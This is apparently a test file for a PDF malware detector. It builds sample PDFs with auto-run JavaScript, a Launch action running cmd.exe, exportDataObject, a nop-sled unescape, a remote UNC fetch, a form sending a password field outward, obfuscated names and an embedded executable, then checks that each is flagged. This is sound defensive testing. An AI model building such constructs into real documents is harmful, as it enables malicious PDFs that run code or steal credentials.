import assert from 'node:assert/strict'
import { describe, test } from 'node:test'
import { armarExe, armarPdf, unir } from '../../eval/armarArchivos.js'
import { inspeccionarArchivo } from './inspeccionArchivo.js'
import { claseDeJs, leerEstructura, senalesDeEstructura } from './pdfEstructura.js'

const verAdjunto = (adjunto) => (adjunto.bytes ? inspeccionarArchivo({ nombre: adjunto.nombre, bytes: adjunto.bytes }, { contexto: 'adentro', nivel: 1 }) : null)
const ids = (opciones) => senalesDeEstructura(leerEstructura(armarPdf(opciones)), verAdjunto).senales.map((senal) => senal.id)

describe('claseDeJs', () => {
  test('separa las cuentas de un formulario de lo que hace daño', () => {
    assert.equal(claseDeJs('AFNumber_Format(2, 0, 0, 0, "$", true);'), 'calculo')
    assert.equal(claseDeJs('// nada\n'), 'calculo')
    assert.equal(claseDeJs('app.alert("hola")'), 'comun')
    assert.equal(claseDeJs('app.launchURL("https://example.com")'), 'sale')
    assert.equal(claseDeJs('this.exportDataObject({ cName: "a.exe", nLaunch: 2 })'), 'malo')
    assert.equal(claseDeJs('var x = unescape("%u9090%u9090")'), 'malo')
  })

  test('un comentario no tapa lo que viene después', () => {
    assert.equal(claseDeJs('/* AFNumber_Format(2) */ app.launchURL("https://example.com")'), 'sale')
    assert.equal(claseDeJs('// app.launchURL("https://example.com")\nAFSimple_Calculate("SUM", ["a"]);'), 'calculo')
    assert.equal(claseDeJs('AFNumber_Format(2, 0); app.alert("hola")'), 'comun')
    assert.equal(claseDeJs('/* sin cerrar app.launchURL("https://example.com")'), 'sale')
  })
})

describe('lo que un PDF puede esconder', () => {
  const casos = {
    'código al abrir': [{ catalogo: '/OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >>' }, ['pdf_js', 'pdf_solo']],
    'código en la lista de nombres': [{ catalogo: '/Names << /JavaScript << /Names [(a) 6 0 R] >> >>', objetos: ['<< /S /JavaScript /JS (app.alert\\(1\\)) >>'] }, ['pdf_js', 'pdf_solo']],
    'un ataque conocido': [{ catalogo: '/OpenAction << /S /JavaScript /JS (this.exportDataObject\\({cName:"a", nLaunch:2}\\)) >>' }, ['pdf_js_malo']],
    'un programa': [{ catalogo: '/OpenAction << /S /Launch /Win << /F (cmd.exe) /P (/c calc) >> >>' }, ['pdf_lanza']],
    'un sitio que se abre solo': [{ catalogo: '/OpenAction << /S /URI /URI (https://example.com) >>' }, ['pdf_sitio_solo']],
    'un archivo de otra computadora': [{ catalogo: '/OpenAction << /S /GoToR /F (\\\\\\\\200.1.2.3\\\\a.pdf) /D [0 /Fit] >>' }, ['pdf_red']],
    'órdenes disfrazadas': [{ catalogo: '/OpenAction << /S /J#61vaScript /JS (app.alert\\(1\\)) >>' }, ['pdf_js', 'pdf_solo', 'pdf_disfrazado']],
    'un formulario que manda la clave afuera': [
      { catalogo: '/AcroForm << /Fields [6 0 R] >>', objetos: ['<< /FT /Tx /T (clave) /A << /S /SubmitForm /F (https://example.com/x) >> >>'] },
      ['pdf_pide'],
    ],
    'otro archivo pegado al final': [{ cola: unir('\n', 'MZ', new Uint8Array(58), 'zzPE\0\0') }, ['pdf_doble']],
  }
  for (const [nombre, [opciones, esperadas]] of Object.entries(casos)) test(nombre, () => assert.deepEqual(ids(opciones), esperadas))

  test('un programa adjunto', () => {
    const programa = armarExe()
    assert.deepEqual(ids({
      catalogo: '/Names << /EmbeddedFiles << /Names [(a) 6 0 R] >> >>',
      objetos: ['<< /Type /Filespec /F (factura.exe) /EF << /F 7 0 R >> >>', unir(`<< /Type /EmbeddedFile /Length ${programa.length} >>\nstream\n`, programa, '\nendstream')],
    }), ['pdf_adjunto_malo'])
  })
})

describe('lo común no marca nada', () => {
  const casos = {
    'una factura': {},
    'abrir en la página 1': { catalogo: '/OpenAction [3 0 R /XYZ null null 0]' },
    'un enlace': { pagina: '/Annots [<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A << /S /URI /URI (https://www.afip.gob.ar) >> >>]' },
    'un formulario con cuentas': { catalogo: '/AcroForm << /Fields [6 0 R] >>', objetos: ['<< /FT /Tx /T (total) /AA << /F << /S /JavaScript /JS (AFNumber_Format\\(2, 0, 0, 0, "$", true\\);) >> >> >>'] },
  }
  for (const [nombre, opciones] of Object.entries(casos)) test(nombre, () => assert.deepEqual(ids(opciones), []))
})

test('un PDF mal armado a propósito no hace fallar la lectura', () => {
  const casos = [
    { catalogo: '/Names << /JavaScript << /Names 5 >> /EmbeddedFiles << /Names (a) >> >>' },
    { catalogo: '/Names << /JavaScript 6 0 R >>', objetos: ['<< /Kids true >>'] },
    { catalogo: '/Names << /JavaScript 6 0 R >>', objetos: ['<< /Kids [6 0 R 6 0 R 6 0 R] >>'] },
    { objetos: ['<< /Type /Filespec /F (a.exe) /EF /X >>'] },
    { objetos: ['<< /Type /Filespec /F (a.exe) /EF << /F 5 >> >>'] },
    { objetos: ['<< /S /JavaScript /JS [1 2] >>', '<< /S /Launch /Win 5 >>', '<< /S /URI /URI 7 >>'] },
  ]
  for (const caso of casos) assert.doesNotThrow(() => ids(caso), JSON.stringify(caso))
})

test('de un PDF cortado o vacío se sabe que no se leyó entero', () => {
  const entero = armarPdf({ texto: 'Hola', comprimir: true })
  assert.equal(leerEstructura(entero).incompleto, false)
  assert.equal(leerEstructura(new TextEncoder().encode('%PDF-1.4\nnada')).objetos, 0)
})

test('leerEstructura separa los enlaces de lo que se abre solo', () => {
  const datos = leerEstructura(armarPdf({
    catalogo: '/OpenAction << /S /URI /URI (https://solo.example.com) >>',
    pagina: '/Annots [<< /Type /Annot /Subtype /Link /Rect [0 0 1 1] /A << /S /URI /URI (https://tocado.example.com) >> >>]',
  }))
  assert.deepEqual(datos.automaticos, ['https://solo.example.com'])
  assert.deepEqual(datos.enlaces, ['https://tocado.example.com'])
  assert.equal(datos.paginas, 1)
})
